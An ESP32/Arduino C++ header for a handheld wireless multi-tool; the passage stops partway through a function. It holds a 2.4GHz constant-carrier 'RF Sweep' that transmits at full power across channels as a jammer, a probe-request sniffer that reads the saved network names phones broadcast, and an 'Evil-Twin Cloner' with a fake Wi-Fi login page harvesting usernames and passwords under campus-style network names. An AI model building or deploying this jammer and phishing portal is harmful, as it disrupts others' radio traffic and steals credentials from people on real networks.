#pragma once
#include <Arduino.h>
#include <SPI.h>
#include <RF24.h>
#include <esp_bt.h>
#include <esp_wifi.h>
#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <SD.h>
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#include "Config.h"
#include "Display.h"

SPIClass* hspi = nullptr;
RF24 radio(NRF_CE, NRF_CSN, 16000000);

bool nrfInitialized = false;
bool nrfActive = false;
uint8_t nrfMode = 0; // 0 = Full Sweep (0-78), 1 = 2-Channel Hopping
uint8_t hopChannel = 45;
uint8_t hopDir = 0;

void stopwatch(uint32_t elapsed) {
  header("Stopwatch");
  line(0, String(elapsed / 1000) + " seconds");
  line(3, "BACK: exit");
  finish();
}

void counter(int count) {
  header("Counter");
  line(0, String(count));
  line(2, "UP/DOWN: change");
  line(3, "BACK: exit");
  finish();
}

void startRFModule() {
  WiFi.mode(WIFI_OFF);
  esp_wifi_stop();

  if (!hspi) {
    hspi = new SPIClass(HSPI);
    hspi->begin(14, 12, 13, NRF_CSN);
  }

  nrfInitialized = radio.begin(hspi);
  if (nrfInitialized) {
    delay(50);
    radio.setAutoAck(false);
    radio.stopListening();
    radio.setRetries(0, 0);
    radio.setPayloadSize(5);
    radio.setAddressWidth(3);
    radio.setPALevel(RF24_PA_MAX, true);
    radio.setDataRate(RF24_2MBPS);
    radio.setCRCLength(RF24_CRC_DISABLED);
    radio.startConstCarrier(RF24_PA_MAX, hopChannel);
    nrfActive = true;
  } else {
    nrfActive = false;
  }
}

void stopRFModule() {
  if (nrfInitialized && nrfActive) {
    radio.stopConstCarrier();
    radio.powerDown();
  }
  nrfActive = false;
}

void stepRFModule() {
  if (!nrfInitialized || !nrfActive) return;

  if (nrfMode == 0) {
    for (uint8_t ch = 0; ch < 79; ch++) {
      radio.setChannel(ch);
    }
  } else {
    if (hopDir == 0) {
      hopChannel += 2;
      if (hopChannel > 79) hopDir = 1;
    } else {
      hopChannel -= 2;
      if (hopChannel < 2) hopDir = 0;
    }
    radio.setChannel(hopChannel);
  }
}

void drawRFModule() {
  header("2.4GHz RF Sweep");
  if (!nrfInitialized) {
    line(0, "nRF24 init FAILED!");
    line(1, "Check HSPI wiring");
    line(3, "BACK: exit");
  } else {
    line(0, nrfMode == 0 ? "Mode: Full Sweep" : "Mode: 2-Step Hop");
    line(1, "Status: TX ACTIVE");
    line(2, "OK: Switch Mode");
    line(3, "BACK: Stop & Exit");
  }
  finish();
}

// ============================================================
// MODULE: RF SIGNAL DIRECTION-FINDING "GEIGER COUNTER"
// ============================================================
enum GeigerSubMode {
  GEIGER_NRF_24 = 0,
  GEIGER_WIFI_LOCK = 1
};

bool geigerActive = false;
GeigerSubMode geigerMode = GEIGER_NRF_24;
uint8_t geigerNrfCh = 37;
int geigerSignalPct = 0;
int geigerPeakPct = 0;
unsigned long lastGeigerTick = 0;

uint8_t targetBssid[6] = {0};
char targetSsid[18] = "No APs";
uint8_t targetChannel = 1;
int targetRssi = -95;
int targetPeakRssi = -95;
unsigned long lastBeaconSeen = 0;

void IRAM_ATTR geigerWifiSniffer(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!geigerActive || geigerMode != GEIGER_WIFI_LOCK) return;
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;

  const wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* payload = pkt->payload;
  if (pkt->rx_ctrl.sig_len < 24) return;

  bool matchAddr2 = (memcmp(payload + 10, targetBssid, 6) == 0);
  bool matchAddr3 = (memcmp(payload + 16, targetBssid, 6) == 0);

  if (matchAddr2 || matchAddr3) {
    targetRssi = pkt->rx_ctrl.rssi;
    lastBeaconSeen = millis();
  }
}

void lockStrongestWifiTarget() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  int n = WiFi.scanNetworks(false, true);
  if (n > 0) {
    int bestIdx = 0;
    for (int i = 1; i < n; i++) {
      if (WiFi.RSSI(i) > WiFi.RSSI(bestIdx)) bestIdx = i;
    }
    memcpy(targetBssid, WiFi.BSSID(bestIdx), 6);
    String s = WiFi.SSID(bestIdx);
    if (s.length() == 0) s = "<Hidden>";
    s.substring(0, 16).toCharArray(targetSsid, sizeof(targetSsid));
    targetChannel = WiFi.channel(bestIdx);
    targetRssi = WiFi.RSSI(bestIdx);
    targetPeakRssi = targetRssi;
  } else {
    strcpy(targetSsid, "No AP Found");
    targetRssi = -95;
    targetPeakRssi = -95;
  }
  WiFi.scanDelete();

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&geigerWifiSniffer);
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
}

void initGeigerDF() {
  geigerActive = true;
  geigerSignalPct = 0;
  geigerPeakPct = 0;
  lastGeigerTick = 0;

  if (geigerMode == GEIGER_NRF_24) {
    esp_wifi_set_promiscuous(false);
    if (!hspi) {
      hspi = new SPIClass(HSPI);
      hspi->begin(14, 12, 13, NRF_CSN);
    }
    radio.begin(hspi, NRF_CE, NRF_CSN);
    radio.stopConstCarrier();
    radio.setAutoAck(false);
    radio.disableCRC();
    radio.setDataRate(RF24_2MBPS);
    radio.setChannel(geigerNrfCh);
    radio.startListening();
  } else {
    radio.stopListening();
    radio.powerDown();
    lockStrongestWifiTarget();
  }
}

void stopGeigerDF() {
  geigerActive = false;
  esp_wifi_set_promiscuous(false);
  radio.stopListening();
  radio.powerDown();
}

void updateGeigerDF() {
  if (!geigerActive) return;
  if (millis() - lastGeigerTick < 50) return;
  lastGeigerTick = millis();

  if (geigerMode == GEIGER_NRF_24) {
    radio.setChannel(geigerNrfCh);
    radio.startListening();
    delayMicroseconds(150);

    int hits = 0;
    const int samples = 80;
    for (int i = 0; i < samples; i++) {
      if (radio.testRPD() || radio.testCarrier()) {
        hits++;
      }
      delayMicroseconds(250);
    }

    int instantPct = constrain((hits * 100) / 25, 0, 100);
    geigerSignalPct = (geigerSignalPct * 2 + instantPct * 3) / 5;
    if (geigerSignalPct > geigerPeakPct) geigerPeakPct = geigerSignalPct;
  } else {
    if (millis() - lastBeaconSeen > 1500 && targetRssi > -95) {
      targetRssi -= 2;
    }
    if (targetRssi > targetPeakRssi) targetPeakRssi = targetRssi;
  }
}

void drawGeigerBar(int pct, int peakPct) {
  oled.drawFrame(0, 49, 128, 12);
  int fillW = constrain(map(pct, 0, 100, 0, 124), 0, 124);
  if (fillW > 0) {
    oled.drawBox(2, 51, fillW, 8);
  }
  int peakX = constrain(map(peakPct, 0, 100, 2, 125), 2, 125);
  oled.drawVLine(peakX, 48, 14);
}

void drawGeigerDF() {
  if (geigerMode == GEIGER_NRF_24) {
    header("Geiger DF [nRF24]");
    int freqMhz = 2400 + geigerNrfCh;
    line(0, "Ch:" + String(geigerNrfCh) + " (" + String(freqMhz) + "MHz)");
    line(1, "Sig:" + String(geigerSignalPct) + "% Peak:" + String(geigerPeakPct) + "%");
    line(2, "UP/DN:Ch OK:WiFiMode");
    drawGeigerBar(geigerSignalPct, geigerPeakPct);
    finish();
  } else {
    header("Geiger DF [WiFi]");
    char macStr[18];
    snprintf(macStr, sizeof(macStr), "%02X:%02X:%02X:%02X:%02X:%02X",
             targetBssid[0], targetBssid[1], targetBssid[2],
             targetBssid[3], targetBssid[4], targetBssid[5]);
    line(0, String(targetSsid) + " C" + String(targetChannel));
    line(1, String(macStr));
    line(2, "RSSI:" + String(targetRssi) + " Pk:" + String(targetPeakRssi));
    int pct = constrain(map(targetRssi, -95, -30, 0, 100), 0, 100);
    int pkPct = constrain(map(targetPeakRssi, -95, -30, 0, 100), 0, 100);
    drawGeigerBar(pct, pkPct);
    finish();
  }
}

// ==========================================
// PAGE 10: Wi-Fi CSI Motion & Presence Radar
// ==========================================
bool csiActive = false;
char csiTargetSsid[18] = "Scanning...";
uint8_t csiTargetBssid[6] = {0};
uint8_t csiChannel = 1;
bool csiHasTarget = false;

volatile float csiInstantMotion = 0.0f;
volatile uint32_t csiPacketCount = 0;
float prevSubcarrierAmp[32] = {0};
bool hasPrevFrame = false;

float csiSmooth = 0.0f;
float csiBaseline = 2.0f;
int csiHistory[64] = {0};
int csiHistIdx = 0;
unsigned long lastCsiDraw = 0;

void IRAM_ATTR wifiCsiCallback(void* ctx, wifi_csi_info_t* data) {
  if (!csiActive || !data || !data->buf || data->len < 64) return;
  if (csiHasTarget && memcmp(data->mac, csiTargetBssid, 6) != 0) return;

  int8_t* buf = data->buf;
  float frameDiff = 0.0f;
  int count = 0;

  for (int i = 8; i < 72 && (i + 1) < data->len; i += 2) {
    float imag = (float)buf[i];
    float real = (float)buf[i + 1];
    float amp = sqrtf(real * real + imag * imag);

    if (hasPrevFrame) {
      frameDiff += fabsf(amp - prevSubcarrierAmp[count]);
    }
    prevSubcarrierAmp[count] = amp;
    count++;
    if (count >= 32) break;
  }

  if (hasPrevFrame && count > 0) {
    float avgDiff = frameDiff / (float)count;
    csiInstantMotion = (csiInstantMotion * 0.7f) + (avgDiff * 0.3f);
  }
  hasPrevFrame = true;
  csiPacketCount++;
}

void lockCsiRouter() {
  csiHasTarget = false;
  hasPrevFrame = false;
  csiInstantMotion = 0.0f;
  csiSmooth = 0.0f;
  csiBaseline = 2.0f;

  esp_wifi_set_csi(false);
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);

  int n = WiFi.scanNetworks(false, true);
  if (n > 0) {
    int best = 0;
    for (int i = 1; i < n; i++) {
      if (WiFi.RSSI(i) > WiFi.RSSI(best)) best = i;
    }
    memcpy(csiTargetBssid, WiFi.BSSID(best), 6);
    csiChannel = WiFi.channel(best);
    String s = WiFi.SSID(best);
    if (s.length() == 0) s = "<Hidden AP>";
    s.substring(0, 15).toCharArray(csiTargetSsid, sizeof(csiTargetSsid));
    csiHasTarget = true;
  } else {
    strcpy(csiTargetSsid, "Any WiFi Ch1");
    csiChannel = 1;
  }
  WiFi.scanDelete();

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(csiChannel, WIFI_SECOND_CHAN_NONE);

  wifi_csi_config_t csi_config = {};
  csi_config.lltf_en = true;
  csi_config.htltf_en = true;
  csi_config.stbc_htltf2_en = true;
  csi_config.ltf_merge_en = true;
  csi_config.channel_filter_en = false;
  csi_config.manu_scale = false;

  esp_wifi_set_csi_config(&csi_config);
  esp_wifi_set_csi_rx_cb(&wifiCsiCallback, NULL);
  esp_wifi_set_csi(true);
}

void initCsiRadar() {
  csiActive = true;
  csiPacketCount = 0;
  for (int i = 0; i < 64; i++) csiHistory[i] = 0;
  lockCsiRouter();
}

void stopCsiRadar() {
  csiActive = false;
  esp_wifi_set_csi(false);
  esp_wifi_set_csi_rx_cb(NULL, NULL);
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

void updateCsiRadar() {
  if (!csiActive) return;
  if (millis() - lastCsiDraw < 60) return;
  lastCsiDraw = millis();

  float current = csiInstantMotion;
  csiSmooth = (csiSmooth * 0.65f) + (current * 0.35f);

  if (csiSmooth < csiBaseline * 1.3f) {
    csiBaseline = (csiBaseline * 0.96f) + (csiSmooth * 0.04f);
  }
  if (csiBaseline < 0.8f) csiBaseline = 0.8f;

  float delta = max(0.0f, csiSmooth - csiBaseline);
  int motionPct = constrain((int)((delta / (csiBaseline * 1.8f + 1.5f)) * 100.0f), 0, 100);

  csiHistory[csiHistIdx] = motionPct;
  csiHistIdx = (csiHistIdx + 1) % 64;
}

void drawCsiRadar() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_5x7_tf);

  int latestPct = csiHistory[(csiHistIdx + 63) % 64];
  bool isMoving = (latestPct >= 22);

  oled.setCursor(2, 9);
  oled.print("CSI");

  const char* topBadge = isMoving ? "MOVEMENT DETECTED" : "STABLE";
  int badgeW = oled.getStrWidth(topBadge);
  oled.setCursor(126 - badgeW, 9);
  oled.print(topBadge);

  oled.drawHLine(2, 13, 124);

  const int gridY[4] = {20, 26, 32, 38};
  for (int g = 0; g < 4; g++) {
    for (int x = 4; x < 124; x += 4) {
      oled.drawPixel(x, gridY[g]);
    }
  }

  int prevX = 4;
  int prevY = 29;
  for (int i = 0; i < 30; i++) {
    int idx = (csiHistIdx + 34 + i) % 64;
    int amp = map(csiHistory[idx], 0, 100, 1, 10);

    int phase = (csiHistIdx + i) % 4;
    float mult = (phase == 0) ? -1.0f : (phase == 1) ? -0.35f : (phase == 2) ? 1.0f : 0.35f;

    int x = 4 + (i * 4);
    int y = constrain(29 + (int)(mult * amp), 17, 41);

    if (i > 0) {
      oled.drawLine(prevX, prevY, x, y);
    }
    prevX = x;
    prevY = y;
  }

  oled.setCursor(2, 51);
  oled.print(isMoving ? "VARIANCE: HIGH" : "VARIANCE: LOW");

  oled.setCursor(2, 61);
  oled.print(isMoving ? "ENVIRONMENT CHANGING" : "ENVIRONMENT STABLE");

  oled.sendBuffer();
}

// ==========================================
// PAGE 11: Probe Request Leak Reader
// ==========================================
#define MAX_PROBES 12

struct ProbeEntry {
  char ssid[18];
  char macTail[9];
  int rssi;
  unsigned long lastSeen;
};

ProbeEntry probeList[MAX_PROBES];
int probeCount = 0;
int probeScroll = 0;
uint8_t probeChannel = 1;
bool probeActive = false;
unsigned long lastProbeHop = 0;
unsigned long lastProbeDraw = 0;

void IRAM_ATTR wifiProbeCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!probeActive || type != WIFI_PKT_MGMT) return;

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* payload = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 28) return;

  if ((payload[0] & 0xFC) != 0x40) return;

  if (payload[24] != 0x00) return;
  uint8_t ssidLen = payload[25];
  if (ssidLen == 0 || ssidLen > 32 || (26 + ssidLen) > len) return;

  char ssidBuf[18];
  int copyLen = min((int)ssidLen, 16);
  for (int i = 0; i < copyLen; i++) {
    char c = (char)payload[26 + i];
    ssidBuf[i] = (c >= 32 && c <= 126) ? c : '?';
  }
  ssidBuf[copyLen] = '\0';

  char macBuf[9];
  snprintf(macBuf, sizeof(macBuf), "%02X:%02X:%02X", payload[13], payload[14], payload[15]);

  for (int i = 0; i < probeCount; i++) {
    if (strcmp(probeList[i].ssid, ssidBuf) == 0) {
      probeList[i].rssi = pkt->rx_ctrl.rssi;
      probeList[i].lastSeen = millis();
      strcpy(probeList[i].macTail, macBuf);
      return;
    }
  }

  int slot = probeCount;
  if (probeCount < MAX_PROBES) {
    probeCount++;
  } else {
    slot = 0;
    for (int i = 1; i < MAX_PROBES; i++) {
      if (probeList[i].lastSeen < probeList[slot].lastSeen) slot = i;
    }
  }

  strcpy(probeList[slot].ssid, ssidBuf);
  strcpy(probeList[slot].macTail, macBuf);
  probeList[slot].rssi = pkt->rx_ctrl.rssi;
  probeList[slot].lastSeen = millis();
}

void initProbeSniffer() {
  probeActive = true;
  probeCount = 0;
  probeScroll = 0;
  probeChannel = 1;

  esp_wifi_set_csi(false);
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);

  wifi_promiscuous_filter_t filt = {};
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&wifiProbeCallback);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(probeChannel, WIFI_SECOND_CHAN_NONE);
}

void stopProbeSniffer() {
  probeActive = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  WiFi.mode(WIFI_OFF);
}

void updateProbeSniffer() {
  if (!probeActive) return;
  if (millis() - lastProbeHop >= 250) {
    lastProbeHop = millis();
    probeChannel = (probeChannel % 13) + 1;
    esp_wifi_set_channel(probeChannel, WIFI_SECOND_CHAN_NONE);
  }
}

void drawProbeSniffer() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_5x7_tf);

  oled.setCursor(2, 9);
  oled.print("PROBE LEAK");

  char chStr[16];
  snprintf(chStr, sizeof(chStr), "CH:%02d [%d]", probeChannel, probeCount);
  oled.setCursor(126 - oled.getStrWidth(chStr), 9);
  oled.print(chStr);
  oled.drawHLine(2, 13, 124);

  if (probeCount == 0) {
    oled.setCursor(8, 34);
    oled.print("Listening for phones...");
    oled.setCursor(10, 46);
    oled.print("(Saved Wi-Fi broadcasts)");
  } else {
    for (int row = 0; row < 4; row++) {
      int idx = probeScroll + row;
      if (idx >= probeCount) break;
      int y = 24 + (row * 11);

      oled.setCursor(2, y);
      oled.print(">");
      oled.print(probeList[idx].ssid);

      char rssiStr[8];
      snprintf(rssiStr, sizeof(rssiStr), "%ddB", probeList[idx].rssi);
      oled.setCursor(126 - oled.getStrWidth(rssiStr), y);
      oled.print(rssiStr);
    }
  }
  oled.sendBuffer();
}

// ==========================================
// PAGE 12: 2.4GHz Wireless HID (Mouse/Key) Detector
// ==========================================
bool hidActive = false;
int hidBurstCount = 0;
int hidPeakCh = 2;
int hidActivityPct = 0;
int hidWave[30] = {0};
int hidWaveIdx = 0;
unsigned long lastHidAlert = 0;
unsigned long lastHidDraw = 0;

const uint8_t hidChannels[] = {
  2, 5, 8, 11, 14, 17, 20, 23, 26, 29, 32, 35, 38,
  41, 44, 47, 50, 53, 56, 59, 62, 65, 68, 71, 74, 77, 80
};
const int HID_CH_COUNT = sizeof(hidChannels) / sizeof(hidChannels[0]);

void initHidDetector() {
  hidActive = true;
  hidBurstCount = 0;
  hidActivityPct = 0;
  lastHidAlert = 0;
  for (int i = 0; i < 30; i++) hidWave[i] = 0;

  WiFi.mode(WIFI_OFF);

  if (!hspi) {
    hspi = new SPIClass(HSPI);
    hspi->begin(14, 12, 13, NRF_CSN);
  }
  radio.begin(hspi);
  radio.setAutoAck(false);
  radio.disableCRC();
  radio.setDataRate(RF24_2MBPS);
  radio.setPALevel(RF24_PA_MAX);
  radio.startListening();
}

void stopHidDetector() {
  hidActive = false;
  radio.stopListening();
}

void updateHidDetector() {
  if (!hidActive) return;

  int hitsThisPass = 0;
  int strongestCh = hidPeakCh;

  for (int i = 0; i < HID_CH_COUNT; i++) {
    uint8_t ch = hidChannels[i];
    radio.setChannel(ch);
    radio.startListening();
    delayMicroseconds(160);
    if (radio.testRPD() || radio.testCarrier()) {
      hitsThisPass++;
      strongestCh = ch;
    }
    radio.stopListening();
  }

  if (hitsThisPass > 0) {
    hidPeakCh = strongestCh;
    if (hitsThisPass <= 7) {
      hidBurstCount++;
      lastHidAlert = millis();
      hidActivityPct = constrain(hitsThisPass * 22, 35, 100);
    } else {
      hidActivityPct = max(0, hidActivityPct - 15);
    }
  } else {
    hidActivityPct = max(0, hidActivityPct - 12);
  }

  if (millis() - lastHidDraw >= 60) {
    lastHidDraw = millis();
    hidWave[hidWaveIdx] = hidActivityPct;
    hidWaveIdx = (hidWaveIdx + 1) % 30;
  }
}

void drawHidDetector() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_5x7_tf);

  bool alertNow = (millis() - lastHidAlert < 900) && (lastHidAlert > 0);

  oled.setCursor(2, 9);
  oled.print("2.4G HID");

  const char* badge = alertNow ? "INPUT DETECTED!" : "IDLE";
  oled.setCursor(126 - oled.getStrWidth(badge), 9);
  oled.print(badge);
  oled.drawHLine(2, 13, 124);

  for (int x = 4; x < 124; x += 4) {
    oled.drawPixel(x, 22);
    oled.drawPixel(x, 38);
  }

  int prevX = 4;
  int prevY = 38;
  for (int i = 0; i < 30; i++) {
    int idx = (hidWaveIdx + i) % 30;
    int x = 4 + (i * 4);
    int y = 38 - map(hidWave[idx], 0, 100, 0, 18);
    if (i > 0) oled.drawLine(prevX, prevY, x, y);
    prevX = x;
    prevY = y;
  }

  char line1[26];
  snprintf(line1, sizeof(line1), "BURSTS:%d  CH:%d", hidBurstCount, hidPeakCh);
  oled.setCursor(2, 51);
  oled.print(line1);

  oled.setCursor(2, 61);
  oled.print(alertNow ? "MOUSE / KEY ACTIVITY" : "MOVE WIRELESS MOUSE");

  oled.sendBuffer();
}

// ==========================================
// PAGE 13: Hidden Tracker & Earbud Radar
// ==========================================
BLEScan* pTrackerScan = nullptr;
bool trackerActive = false;
bool trackerBleReady = false;
bool trackerScanningNow = false;
int trackerMode = 0;

char targetName[18] = "NONE";
char targetMac[18] = "";
bool targetLocked = false;
int trkRssi = -100;
float smoothRssi = -100.0f;
unsigned long lastTargetSeen = 0;
unsigned long lastTrackerScan = 0;
unsigned long lastTrackerDraw = 0;

bool isKnownTracker(BLEAdvertisedDevice& dev, char* labelOut) {
  if (dev.haveManufacturerData()) {
    std::string mfg = dev.getManufacturerData();
    if (mfg.length() >= 3) {
      uint8_t b0 = (uint8_t)mfg[0];
      uint8_t b1 = (uint8_t)mfg[1];
      uint8_t b2 = (uint8_t)mfg[2];
      if (b0 == 0x4C && b1 == 0x00) {
        if (b2 == 0x12) {
          strcpy(labelOut, "APPLE AIRTAG/FM");
          return true;
        }
        if (b2 == 0x07) {
          strcpy(labelOut, "APPLE AIRPODS");
          return true;
        }
      }
      if (b0 == 0x75 && b1 == 0x00 && mfg.length() >= 4 && (uint8_t)mfg[2] == 0x42) {
        strcpy(labelOut, "SAMSUNG SMARTTAG");
        return true;
      }
    }
  }

  if (dev.haveServiceUUID()) {
    BLEUUID uuid = dev.getServiceUUID();
    if (uuid.equals(BLEUUID((uint16_t)0xFD5A))) {
      strcpy(labelOut, "SAMSUNG SMARTTAG");
      return true;
    }
    if (uuid.equals(BLEUUID((uint16_t)0xFEED))) {
      strcpy(labelOut, "TILE TRACKER");
      return true;
    }
  }
  return false;
}

const char* getBleVendorName(BLEAdvertisedDevice& dev) {
  if (!dev.haveManufacturerData()) return nullptr;
  std::string mfg = dev.getManufacturerData();
  if (mfg.length() < 2) return nullptr;

  uint16_t companyId = ((uint8_t)mfg[1] << 8) | (uint8_t)mfg[0];
  switch (companyId) {
    case 0x004C: return "APPLE";
    case 0x0075: return "SAMSUNG";
    case 0x00E0: return "GOOGLE";
    case 0x0006: return "MICROSOFT";
    case 0x038F: return "XIAOMI";
    case 0x0087: return "GARMIN";
    case 0x0059: return "NORDIC";
    case 0x015D: return "REALME/OPPO";
    case 0x07A2: return "BOAT/IMAGINE";
    default: return nullptr;
  }
}

class TrackerAdvertisedCallbacks : public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice dev) override {
    if (!trackerActive) return;

    int rssi = dev.getRSSI();
    std::string macStr = dev.getAddress().toString();
    const char* tail = (macStr.length() >= 17) ? macStr.c_str() + 12 : macStr.c_str();
    char label[18] = "BLE DEVICE";
    bool hasRealName = false;

    if (trackerMode == 0) {
      if (!isKnownTracker(dev, label)) return;
      hasRealName = true;
    } else {
      if (dev.haveName() && dev.getName().length() > 0) {
        strncpy(label, dev.getName().c_str(), 16);
        label[16] = '\0';
        hasRealName = true;
      } else {
        const char* vendor = getBleVendorName(dev);
        if (vendor != nullptr) {
          snprintf(label, sizeof(label), "%s %s", vendor, tail);
        } else {
          snprintf(label, sizeof(label), "BLE %s", tail);
        }
      }
    }

    if (targetLocked) {
      if (strcmp(targetMac, macStr.c_str()) != 0) return;
      trkRssi = rssi;
      lastTargetSeen = millis();
      if (hasRealName) {
        strcpy(targetName, label);
      }
      return;
    }

    bool isSame = (strcmp(targetMac, macStr.c_str()) == 0);
    bool isExpired = (millis() - lastTargetSeen > 3500);
    if (isSame || isExpired || rssi > trkRssi) {
      if (!isSame || hasRealName || strncmp(targetName, "SCANNING", 8) == 0 || strncmp(targetName, "BLE ", 4) == 0) {
        strcpy(targetName, label);
      }
      strncpy(targetMac, macStr.c_str(), 17);
      targetMac[17] = '\0';
      trkRssi = rssi;
      lastTargetSeen = millis();
    }
  }
};

TrackerAdvertisedCallbacks trackerCallbacks;

void onTrackerScanComplete(BLEScanResults results) {
  trackerScanningNow = false;
  if (pTrackerScan != nullptr) {
    pTrackerScan->clearResults();
  }
}

void initTrackerRadar() {
  trackerActive = true;
  trackerScanningNow = false;
  targetLocked = false;
  trkRssi = -100;
  smoothRssi = -100.0f;
  lastTargetSeen = 0;
  lastTrackerScan = 0;
  strcpy(targetName, "SCANNING...");
  targetMac[0] = '\0';

  if (!trackerBleReady) {
    if (!BLEDevice::getInitialized()) {
      BLEDevice::init("");
    }
    pTrackerScan = BLEDevice::getScan();
    pTrackerScan->setAdvertisedDeviceCallbacks(&trackerCallbacks, true);
    pTrackerScan->setActiveScan(true);
    pTrackerScan->setInterval(100);
    pTrackerScan->setWindow(50);
    trackerBleReady = true;
  }
}

void stopTrackerRadar() {
  trackerActive = false;
  if (pTrackerScan != nullptr) {
    pTrackerScan->stop();
    pTrackerScan->clearResults();
  }
  trackerScanningNow = false;
}

void updateTrackerRadar() {
  if (!trackerActive || !trackerBleReady || pTrackerScan == nullptr) return;

  if (!trackerScanningNow && (millis() - lastTrackerScan >= 250)) {
    lastTrackerScan = millis();
    trackerScanningNow = true;
    pTrackerScan->start(1, onTrackerScanComplete, false);
  }

  if (millis() - lastTargetSeen < 3500 && lastTargetSeen > 0) {
    if (smoothRssi < -95.0f) smoothRssi = (float)trkRssi;
    else smoothRssi = (smoothRssi * 0.65f) + ((float)trkRssi * 0.35f);
  } else {
    smoothRssi = -100.0f;
    if (!targetLocked) strcpy(targetName, "SCANNING...");
  }
}

void drawTrackerRadar() {
  oled.clearBuffer();
  oled.setFont(u8g2_font_5x7_tf);

  bool hasSignal = (millis() - lastTargetSeen < 3500) && (lastTargetSeen > 0);
  int pct = hasSignal ? constrain(map((int)smoothRssi, -92, -38, 5, 100), 5, 100) : 0;

  oled.setCursor(2, 9);
  oled.print(trackerMode == 0 ? "TRACKER RADAR" : "BUDS/BLE FINDER");

  const char* zone = !hasSignal ? "SEARCH" : (pct >= 75) ? "HOT!" : (pct >= 40) ? "WARM" : "COLD";
  oled.setCursor(126 - oled.getStrWidth(zone), 9);
  oled.print(zone);
  oled.drawHLine(2, 13, 124);

  oled.setCursor(2, 24);
  if (targetLocked) oled.print("[L] ");
  oled.print(targetName);

  oled.drawFrame(2, 29, 124, 14);
  int fillW = map(pct, 0, 100, 0, 120);
  if (fillW > 0) {
    oled.drawBox(4, 31, fillW, 10);
  }

  char rssiLine[28];
  if (hasSignal) {
    snprintf(rssiLine, sizeof(rssiLine), "SIG:%ddBm  PROX:%d%%", (int)smoothRssi, pct);
  } else {
    snprintf(rssiLine, sizeof(rssiLine), "NO BEACON IN RANGE");
  }
  oled.setCursor(2, 52);
  oled.print(rssiLine);

  oled.setCursor(2, 62);
  oled.print(targetLocked ? "OK:UNLOCK  UP/DN:MODE" : "OK:LOCK    UP/DN:MODE");

  oled.sendBuffer();
}

// =========================================================================
// PAGE 14: DYNAMIC EVIL-TWIN CLONER + CUSTOM SD PORTAL LOADER
// =========================================================================
DNSServer portalDns;
WebServer portalWeb(80);
bool portalActive = false;
bool portalSelectMode = true;
int portalCursor = 0;
int portalHitCount = 0;
char lastCapturedUser[24] = "WAITING...";
char lastCapturedPass[24] = "---";
bool sdLootReady = false;
bool sdCustomHtmlReady = false;

struct CloneTarget {
  char ssid[33];
  int channel;
  int rssi;
  bool isLiveScan;
};

#define MAX_CLONE_TARGETS 16
CloneTarget cloneList[MAX_CLONE_TARGETS];
int cloneListCount = 0;
int activeCloneIdx = 0;

const char* defaultPortalPresets[] = {
  "LU_Campus_WiFi_5G",
  "FoET_Lab_Guest",
  "Free_Student_WiFi",
  "EduRoam_Setup"
};

const char PORTAL_HTML_FALLBACK[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>%SSID% - Authentication</title>
  <style>
    body { font-family: Arial, sans-serif; background: #0f172a; color: #f8fafc; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .card { background: #1e293b; padding: 24px; border-radius: 12px; width: 90%; max-width: 340px; box-shadow: 0 8px 24px rgba(0,0,0,0.4); }
    h2 { margin-top: 0; color: #38bdf8; font-size: 19px; }
    .ssid { color: #e2e8f0; font-weight: bold; }
    p { font-size: 13px; color: #94a3b8; }
    input { width: 100%; padding: 10px; margin: 8px 0; border-radius: 6px; border: 1px solid #334155; background: #0f172a; color: #fff; box-sizing: border-box; }
    button { width: 100%; padding: 11px; margin-top: 10px; border: none; border-radius: 6px; background: #0284c7; color: #fff; font-weight: bold; font-size: 15px; cursor: pointer; }
  </style>
</head>
<body>
  <div class="card">
    <h2>Wi-Fi Session Verification</h2>
    <p>Sign in to continue on <span class="ssid">%SSID%</span>.</p>
    <form action="/login" method="POST">
      <input type="text" name="user" placeholder="Username / Student ID" required>
      <input type="password" name="pass" placeholder="Wi-Fi Password" required>
      <button type="submit">Authenticate</button>
    </form>
  </div>
</body>
</html>
)rawliteral";

void scanCloneTargets() {
  cloneListCount = 0;

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  int n = WiFi.scanNetworks(false, false, false, 200);
  for (int i = 0; i < n && cloneListCount < (MAX_CLONE_TARGETS - 4); i++) {
    String s = WiFi.SSID(i);
    if (s.length() == 0) continue;
    bool dup = false;
    for (int j = 0; j < cloneListCount; j++) {
      if (strcmp(cloneList[j].ssid, s.c_str()) == 0) { dup = true; break; }
    }
    if (dup) continue;

    strncpy(cloneList[cloneListCount].ssid, s.c_str(), 32);
    cloneList[cloneListCount].ssid[32] = '\0';
    cloneList[cloneListCount].channel = WiFi.channel(i);
    cloneList[cloneListCount].rssi = WiFi.RSSI(i);
    cloneList[cloneListCount].isLiveScan = true;
    cloneListCount++;
  }
  WiFi.scanDelete();
  WiFi.mode(WIFI_OFF);

